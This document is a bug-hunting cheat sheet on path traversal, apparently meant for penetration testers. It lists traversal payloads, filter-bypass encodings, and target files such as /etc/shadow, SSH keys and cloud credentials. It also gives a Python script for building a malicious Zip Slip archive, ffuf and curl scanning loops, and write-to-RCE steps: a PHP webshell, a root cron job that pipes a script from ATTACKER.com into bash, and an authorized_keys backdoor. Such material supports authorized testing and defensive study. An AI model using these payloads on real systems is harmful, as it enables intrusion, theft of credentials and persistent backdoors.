# Hunt: Path Traversal

## Overview

Path traversal (directory traversal) lets attackers read or write files outside the intended directory by injecting `../` sequences into file paths.

## Entry Points

| Location | Example |
|----------|---------|
| URL path segment | `/download/../../etc/passwd` |
| Query parameter | `?file=../../etc/passwd` |
| POST body | `{"filename":"../secret.txt"}` |
| Cookie | `Cookie: template=../../etc/passwd` |
| HTTP header | `X-File: ../../etc/passwd` |
| Filename in multipart | `filename="../../webroot/shell.php"` |
| Archive extraction (Zip Slip) | Archive contains `../../etc/cron.d/evil` |

## Basic Payloads

### Linux
```
../../etc/passwd
../../../etc/passwd
../../../../etc/passwd
../../../../../../../../../etc/passwd

# Windows (also try forward slashes on Windows)
..\..\..\windows\win.ini
..\..\..\..\windows\system32\drivers\etc\hosts
```

## Filter Bypass

### Stripped `../` Bypass

```
# Double sequences (if ../ stripped non-recursively)
....//....//....//etc/passwd
..././..././..././etc/passwd

# URL encoding
..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd

# Double URL encoding
..%252F..%252F..%252Fetc%252Fpasswd

# Unicode
..%c0%af..%c0%afetc%c0%afpasswd
..%ef%bc%8f..%ef%bc%8f (fullwidth slash)

# Null byte (PHP < 5.3.4)
../../etc/passwd%00.jpg
../../etc/passwd%00
```

### Absolute Path (If Only Relative Filtered)

```
/etc/passwd
C:\Windows\win.ini
```

### Backslash Mix

```
..\../etc/passwd
..\/..\/etc/passwd
```

## High-Value Target Files

### Linux
```bash
# Users and auth
/etc/passwd
/etc/shadow

# System info
/etc/hostname
/etc/hosts
/proc/version
/proc/self/cmdline
/proc/self/environ
/proc/self/fd/0

# Web server configs
/etc/apache2/apache2.conf
/etc/apache2/sites-enabled/000-default.conf
/etc/nginx/nginx.conf
/etc/nginx/sites-enabled/default

# App secrets
/var/www/html/.env
/var/www/html/config.php
/app/.env
/opt/app/config.json

# Cloud credentials
/home/ubuntu/.aws/credentials
/root/.aws/credentials

# SSH keys
/root/.ssh/id_rsa
/home/USER/.ssh/id_rsa
/etc/ssh/ssh_host_rsa_key
```

### Windows
```
C:\Windows\win.ini
C:\Windows\system.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\config.php
C:\Users\Administrator\.ssh\id_rsa
```

## Zip Slip (Archive Extraction)

```bash
# Create malicious ZIP with traversal in filename
python3 -c "
import zipfile
zf = zipfile.ZipFile('evil.zip', 'w')
zf.write('/etc/passwd', '../../../../var/www/html/evil.txt')
zf.close()
"

# Or use a tool
zip -j evil.zip evil.txt
# But Python method above lets you set arbitrary internal paths
```

**Upload the ZIP to any endpoint that extracts archives.** If `/var/www/html/evil.txt` is accessible → traversal worked.

## Write Primitives → RCE

```bash
# If you can WRITE files via path traversal:

# 1. Write a PHP webshell
POST /extract
filename: "../../var/www/html/shell.php"
content: "<?php system($_GET['cmd']); ?>"

# 2. Write to crontab
filename: "../../etc/cron.d/backdoor"
content: "* * * * * root curl http://ATTACKER.com/shell.sh | bash"

# 3. Write SSH authorized_keys
filename: "../../root/.ssh/authorized_keys"
content: "ssh-rsa ATTACKER_PUBLIC_KEY"
```

## Testing With Automation

```bash
# ffuf with path traversal wordlist
ffuf -u "https://target.com/api/download?file=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt

# Custom curl test
for PAYLOAD in "../../etc/passwd" "....//....//etc/passwd" "..%2F..%2Fetc%2Fpasswd" "..%252F..%252Fetc%252Fpasswd"; do
  echo "Testing: $PAYLOAD"
  curl -s "https://target.com/download?file=$PAYLOAD" | head -5
  echo "---"
done

# Burp Intruder with traversal payload list
# Burp Scanner also has built-in path traversal checks
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Read `/etc/passwd` | Medium |
| Read app config / `.env` / source code | High |
| Read SSH keys / cloud credentials | Critical |
| Read password hashes (`/etc/shadow`) | Critical |
| Write files → RCE | Critical |
| Zip Slip → write to web root | High-Critical |
| Path traversal in filename only (download) | High |
